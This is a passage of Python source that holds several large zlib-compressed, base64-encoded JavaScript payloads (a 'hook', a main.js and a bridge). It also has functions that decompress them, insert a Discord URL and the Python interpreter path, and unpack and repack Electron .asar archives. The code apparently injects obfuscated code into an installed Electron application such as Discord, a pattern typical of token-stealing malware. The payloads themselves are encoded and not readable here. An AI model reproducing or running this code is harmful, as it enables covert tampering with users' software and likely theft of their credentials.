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'
_MAINJS_B64 = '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'
_BRIDGE_B64 = 'eNqNVm1v2zYQ/q5fceg+iGodzQk6dPDmfVibLcW6JWg8YEAWCIx1ttnKpEpSdoMg/313FG1LtrNGAZKIvJeHz9091Hdw8vIEpqZUej6Cxs9OfuSV5MWLF+f/XL77+xre/vkO7qwq5ziCi8nkCiozlRWcnr3Jh/RzOjp98/psCD+f/AJLqTScVzj11mhYKQnOl8rkFCxRy9pYD5+c0QMwbgDunn75hUXJuZOZNUtYeF/nDu0KLUSHX6VDTvsRvzTo/IXUZYV2AJONJ29eB5ckubi8nsAY0i24NLm6/MhLAWRiGl8Q/M+0sM2cf6AFkSU1an6lrYfHzcuTxg6/0PLN8DaJaOnlL6PxNklKnIEj96JSGoW5+5SNEqBnrfwCNgDaJX6IhpxYoo18bZVHwQzlZbOsXXCGV5D+q9PsmMOsatyC0IScjBCtiNm8vd/lmBkLjAaoPNFd6d02P2F7HP7QtlW1yHr7agba+LDfd+RnarRXusHeRg/B5lk6JjgcsTKydIID9jPh1ynWHs7DH2X0M9MpikvR8zl6kaoy7QcN5HeLehgVVxQhmoQo6oABMlEu8MC1PhbiJrXoaqMdprddQNvV7KgTrlD79JZa30fen2ahls4dllhx03EnUk8+DXJrkrtFQz201s9PZ1xe4FflxTA2HKlAVfDIi1reczVj69FsMIhXNHTJpjLtWrLl+SEeedQZrXNeEdkAdmyNwhkek2+UMK7eKOYcVxHFZgQfuB1GoChwBEpv8b/HePxODdaSzujVEmnCxmfD7JnJ89rUgnIw4NYnNEyvIagu/ZpY9I3VxIb5TJh+k5VDQonWGkvvaUQR5TdteYg+/dBJMq2oUBDlURxXzVggLl5l5sUSnZNzFA6r2QBeyuxI1dm2YC6jFUnSgK8LJGqGHYdSermZ7K14DQC1aywW0k2VGofzZTlq9hdpuGy6wkYJ8lC2zbkEGx4zWLRal74lJaCqnUzua0yJOVnXlZpK7uDvGcpPMF1IS1M1fjrZfqwPqOd+QdFIBkWFWvDRsmzPdefpxN7WeqYqjGIefLdElqb4/XwSmOxQ1+3UmjqJKj+xDT7uhW2rEFulYxADX9HVtx9ZU0UUzVTwj2hbPdo7bAZ0Qwx3Ca1ch6ElNxtOwzMqdBauAUAqI9ylD49p8qTYx/nqiz2FzUvsVX+X8/91/5CCg2nhRHTclaxUScMygNfDYV9u29HpTJ8jfIcydox3so2yF0yP3bLOsrId+S4Rgr9LBsCfIiRvm2H8hvB2wO6UfcxZ2tRb3WwzCi8tlXbcfgYMaCBxafSYGyWjG13azc2yj7n93iroGwEZa22IDmoaWpTVeJj/0MP5B97fGWnL92xgm9rvSUZCDVIUWi6xKGBMX2JFoLYo0tawJS/5D8KzDNE='
_ART_B64 = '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'


def _hook_js():
    return zlib.decompress(base64.b64decode(_HOOK_B64)).decode('utf-8')


def _mainjs():
    js = zlib.decompress(base64.b64decode(_MAINJS_B64)).decode('utf-8')
    js = js.replace('__PYTHON_EXE__', sys.executable.replace(chr(92), chr(92) * 2))
    js = js.replace('__DISCORD_URL__', DISCORD)
    return js


def _bridge_src():
    return zlib.decompress(base64.b64decode(_BRIDGE_B64)).decode('utf-8')


def _art_txt():
    return zlib.decompress(base64.b64decode(_ART_B64)).decode('utf-8')


def _read_asar(path):
    data = open(path, 'rb').read()
    hdr_size = struct.unpack('<I', data[4:8])[0]
    hlen = struct.unpack('<I', data[12:16])[0]
    header = json.loads(data[16:16 + hlen].decode('utf-8'))
    ds = 8 + hdr_size
    files = []

    def walk(node, pre):
        for name in sorted(node.get('files', {}).keys()):
            child = node['files'][name]
            rel = pre + name
            if 'files' in child:
                walk(child, rel + '/')
            elif 'offset' in child and 'size' in child:
                off = int(child['offset'])
                sz = int(child['size'])
                files.append([rel, data[ds + off:ds + off + sz]])

    walk(header, '')
    return files


def _build_asar(files):
    root = {}
    chunks = []
    offset = 0
    for rel, blob in files:
        parts_ = rel.split('/')
        cur = root
        for part in parts_[:-1]:
            cur = cur.setdefault(part, {'files': {}})['files']
        pad = (-offset) % 4
        if pad:
            chunks.append(b'\x00' * pad)
            offset += pad
        cur[parts_[-1]] = {'size': len(blob), 'offset': str(offset)}
        chunks.append(blob)
        offset += len(blob)
